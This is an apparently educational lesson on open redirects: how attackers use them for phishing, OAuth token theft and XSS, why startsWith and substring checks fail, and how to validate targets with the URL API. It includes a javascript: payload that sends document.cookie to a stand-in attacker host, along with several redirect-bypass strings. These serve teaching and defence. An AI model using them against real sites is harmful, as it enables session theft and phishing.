---
summary: An open redirect is an endpoint that sends users to whatever URL a parameter names, letting attackers borrow your trusted domain to reach theirs. You will learn why that matters for phishing, OAuth token theft and XSS, why prefix and substring checks fail, and how to validate redirect targets correctly with the URL API.
difficulty: intermediate
minutes: 30
objectives:
  - Explain what an open redirect is and the three main ways attackers use one
  - Identify server-side and client-side redirect sinks in code
  - Explain why startsWith, substring and regex checks on raw URL strings are bypassable
  - Implement redirect validation by parsing with the URL API and comparing origins, or by using an allow-list of destinations
---

## Introduction

After logging in, most sites send you back where you were. The login link carries that destination in a parameter:

```text
https://shop.example/login?next=/account/orders
```

If the server redirects to whatever `next` contains, an attacker can write:

```text
https://shop.example/login?next=https://shop-example.evil.example/login
```

The link really does start with `https://shop.example`. A user who checks the domain before clicking — as security training tells them to — sees a trusted site. After logging in, they land on a pixel-perfect copy hosted by the attacker that says "Session expired, please log in again", and type their password into it.

That is an **open redirect** (also called an unvalidated redirect): an endpoint that redirects the browser to a destination taken from user input without checking that the destination is one the application intends. It is "open" because anyone can use it to send anyone anywhere.

Open redirects are often rated low or medium severity in isolation, because the redirect itself does not run code or leak data from your site. They matter because they *lend your domain's trust* to the attacker and because they combine with other weaknesses into serious attacks.

## Before you start

- [[b3-url-components]] and [[b3-url-parsing]] — the parts of a URL and how a relative URL is resolved against a base.
- [[b3-url-api]] — `new URL(input, base)` and its `origin` property.
- [[b3-location-assign-replace]] — client-side navigation with `location`.
- [[b3-xss]] — `javascript:` URLs as code.

## The intuition

A redirect endpoint is a receptionist who escorts visitors to "the office named on this slip of paper". If the receptionist checks the slip against the building directory, the system is safe. If they will escort visitors to any address written on the slip, including one across town, then a con artist can hand out slips, and visitors trust the destination because *your* receptionist took them there.

## How attackers use open redirects

### 1. Phishing with a trusted-looking link

As in the introduction. Email filters, chat apps and users all judge links by domain. A link on your domain passes those checks, and the redirect happens after the check. This is the most common real use.

### 2. Stealing OAuth tokens and codes

In OAuth, the identity provider sends the authorisation code (or, in the older implicit flow, an access token in the URL fragment) to a registered `redirect_uri`. Providers often allow any path under a registered domain. If that domain has an open redirect, the attacker sets `redirect_uri` to `https://client.example/redirect?to=https://evil.example`. The provider sends the code to the client's (allowed) URL, and the open redirect forwards the user — and, for fragment-carried tokens, the fragment, which browsers keep across redirects that lack their own fragment — to the attacker. This is why OAuth 2.0 security guidance requires exact `redirect_uri` matching.

### 3. Turning a redirect into XSS

If the redirect is performed *by client-side JavaScript* — `location.href = params.get('next')` — a `javascript:` URL is not a redirect at all; it executes in your origin:

```text
https://shop.example/continue?next=javascript:fetch('https://evil.example/?c='+document.cookie)
```

Server-side redirects with the `Location` header are not exposed to this, because browsers do not follow `Location: javascript:…`. Client-side navigation sinks — `location`, `location.assign`, `window.open`, `a.href`, `iframe.src`, `<meta http-equiv="refresh">` with a user-controlled URL — are DOM XSS sinks as well as redirect sinks.

Open redirects also help bypass other defences: a Server-Side Request Forgery (SSRF) filter that only allows requests to your domain will follow your redirect elsewhere, and a CSP or link allow-list that trusts your domain can be bounced through it.

## Where redirect sinks hide

- Login and logout `next`, `returnTo`, `redirect`, `continue`, `url`, `dest` parameters.
- Link-tracking endpoints: `/click?url=…` for emails and adverts.
- Language or region switchers that "return to the previous page".
- SPA routers that navigate to a URL from the query string after an action.
- Error pages that offer "go back" based on `document.referrer`.

## Why naive checks fail

A browser resolves a redirect target with the URL parser, not with string comparison. Any validation that looks at the raw string is checking something different from what the browser will do. Three common attempts:

```js title="naive-check.js"
const naive = (next) => next.startsWith('/') ? next : '/';
for (const next of ['/account', '//evil.example', '/\\evil.example']) {
  const resolved = new URL(naive(next), 'https://shop.example');
  console.log(JSON.stringify(next).padEnd(18), '->', resolved.href);
}
```

```output
"/account"         -> https://shop.example/account
"//evil.example"   -> https://evil.example/
"/\\evil.example"  -> https://evil.example/
```

The intent was "only allow paths". But `//evil.example` is a **scheme-relative URL**: it means "same scheme, different host". And the URL Standard treats `\` like `/` in special schemes such as `https`, so `/\evil.example` resolves the same way. (The output shows the backslash escaped once by `JSON.stringify`; the input is `/` followed by a single `\`.) Node's `URL` follows the same WHATWG URL Standard that browsers use, so this is the resolution a browser performs.

Other failures:

- **Substring checks**: `next.includes('shop.example')` accepts `https://shop.example.evil.example/` and `https://evil.example/?shop.example`.
- **`startsWith('https://shop.example')`** accepts `https://shop.example.evil.example` and `https://shop.example@evil.example` (everything before `@` is user-info; the host is `evil.example`).
- **Blocklisting `http`**: misses `//`, `javascript:`, `data:`, mixed case, leading whitespace and control characters, which URL parsing strips.

The rule: **parse first, then compare the parsed parts**.

## Validating correctly

### Option A: parse and compare origins

```js title="safe-redirect.js"
const APP_ORIGIN = 'https://shop.example';

function safeRedirectTarget(next) {
  let url;
  try {
    url = new URL(next, APP_ORIGIN);
  } catch {
    return APP_ORIGIN + '/';
  }
  // Compare whole origins: scheme, host and port must all match.
  if (url.origin !== APP_ORIGIN) return APP_ORIGIN + '/';
  // Return the absolute URL: a path such as "//evil.example" is never re-parsed.
  return url.href;
}

const inputs = [
  '/account/orders?page=2',
  'https://evil.example/login',
  '//evil.example/login',
  '/\\evil.example',
  'https://shop.example.evil.example/',
  'javascript:alert(1)',
  'orders',
  'https://shop.example//evil.example',
];
for (const next of inputs) {
  console.log(JSON.stringify(next).padEnd(38), '->', safeRedirectTarget(next));
}
```

```output
"/account/orders?page=2"               -> https://shop.example/account/orders?page=2
"https://evil.example/login"           -> https://shop.example/
"//evil.example/login"                 -> https://shop.example/
"/\\evil.example"                      -> https://shop.example/
"https://shop.example.evil.example/"   -> https://shop.example/
"javascript:alert(1)"                  -> https://shop.example/
"orders"                               -> https://shop.example/orders
"https://shop.example//evil.example"   -> https://shop.example//evil.example
```

How it works, line by line:

- `new URL(next, APP_ORIGIN)` resolves the input exactly as a browser would, relative to your site. Relative paths stay on your origin; scheme-relative and absolute URLs take their own host. Invalid input throws, and we fall back to the home page.
- `url.origin` is the normalised `scheme://host:port`. Comparing it to your origin as a whole rejects other hosts, look-alike subdomains, the `@` trick and other schemes — `javascript:alert(1)` has the opaque origin `"null"`.
- Returning `url.href` rather than `url.pathname` matters. The last input has the path `//evil.example`. Returning just the path would hand the browser `//evil.example`, which it would re-parse as a scheme-relative URL to another host — the validated value and the used value would differ. Returning the absolute URL means the browser navigates to exactly what was checked.

If you serve several of your own origins, compare against a `Set` of allowed origins instead of a single string.

### Option B: do not accept URLs at all

The strongest design avoids taking a URL from the user. Map a short key to a server-side destination (`?next=orders` → `/account/orders`), or store the return path in the session before sending the user to log in. Then there is nothing to validate.

### Option C: an interstitial for genuinely external links

Link-tracking and "leaving our site" features have to redirect externally. Show an interstitial page ("You are leaving shop.example for evil.example — continue?"), or sign the destination URL with an HMAC when you generate the link so that only URLs your system created are accepted.

### Client-side redirects

Apply the same `new URL(...)` origin check before assigning to `location`, and never assign a URL whose `protocol` is not `https:` or `http:`. A strict [[b3-csp|CSP]] without `'unsafe-inline'` also blocks `javascript:` navigations as an extra layer.

## In real systems

Major identity providers reject non-exact `redirect_uri` values precisely because of open-redirect chaining. Bug bounty programmes frequently accept open redirects only when they chain into something larger (OAuth token theft, XSS, SSRF bypass), which tells you where the real risk lies. Framework helpers exist for this check — for example, Django's `url_has_allowed_host_and_scheme` — and using them beats writing your own string logic.

## Common mistakes

- **Validating the string instead of the parsed URL** (`startsWith`, `includes`, regex).
- **Checking the host but not the scheme**, allowing `javascript:` in client-side redirects.
- **Returning the validated path rather than the absolute URL**, which can be re-parsed differently.
- **Trusting `document.referrer` or the `Referer` header** as a redirect target; it can be absent or attacker-influenced.
- **Fixing only the login page** while email-tracking links still bounce anywhere.

## Interview perspective

**"What's an open redirect and is it serious?"** An endpoint redirecting to a user-chosen URL. On its own it enables convincing phishing; chained, it leaks OAuth codes or tokens, becomes XSS if done client-side with `javascript:` URLs, and bypasses SSRF or allow-list filters.

**"How would you validate a `returnTo` parameter?"** Parse with `new URL(value, ourOrigin)`, compare `url.origin` to an allow-list, use the resulting absolute URL, fall back to the home page. Better still, store the return path server-side.

```quiz
Q: Which value passes `next.startsWith('/')` but sends the user to another host?
- [ ] `/account/settings`
- [x] `//evil.example/login`
- [ ] `https://evil.example/login`
> A leading `//` makes a scheme-relative URL, which resolves against the current scheme to a
> different host. The `https://` value does not start with `/`, so the check rejects it;
> `/account/settings` stays on the site. Compare parsed origins instead.
```

```quiz
Q: Why is `location.href = params.get('next')` more dangerous than a server sending `Location: <next>`?
- [ ] Client-side redirects skip the browser's same-origin checks for cookies
- [x] Assigning a `javascript:` URL to `location` runs script in the page's origin
- [ ] Server-side redirects cannot leave the current domain
> Browsers do not execute `javascript:` URLs from a `Location` header, but navigating the
> current window to one through script runs it as the page — a DOM XSS. Server redirects can
> still leave the domain, which is the open-redirect problem itself.
```

## Practice

1. Change `safeRedirectTarget` to accept a set of allowed origins, and add `https://help.shop.example`. Test it with `https://help.shop.example.evil.example`.
2. Find every redirect parameter in an app you know (search for `redirect`, `next`, `returnTo`, `location =`). Which validate correctly?
3. Design a click-tracking link that cannot be abused, using an HMAC signature over the destination.

## Quick revision {#quick-revision}

- Open redirect: redirect destination from user input without validation; borrows your domain's trust.
- Uses: phishing links on a trusted domain; OAuth code/token theft via loose `redirect_uri`; client-side `location = next` with `javascript:` → XSS; SSRF / allow-list bypass.
- Sinks: `next`/`returnTo` params, tracking links, `location`, `window.open`, `a.href`, meta refresh.
- Naive checks fail: `//evil.example` (scheme-relative), `/\evil.example` (backslash = slash), `shop.example.evil.example`, `shop.example@evil.example`, `javascript:`.
- Fix: `new URL(input, ourOrigin)` → compare `.origin` to allow-list → redirect to `.href` (not just the path). Or map keys to server-side destinations; interstitial or signed URLs for external links.

## Key takeaways {#key-takeaways}

- An open redirect lends your domain's credibility to the attacker's destination, which is why it fuels phishing and OAuth attacks.
- Validate what the browser will actually do: parse the URL with the standard parser, then compare the parsed origin.
- String checks on raw URLs are bypassed by scheme-relative URLs, backslashes, user-info and look-alike hosts.
- Client-side redirects are also DOM XSS sinks, so check the scheme as well as the host.
- The safest redirect parameter is one that does not contain a URL at all.
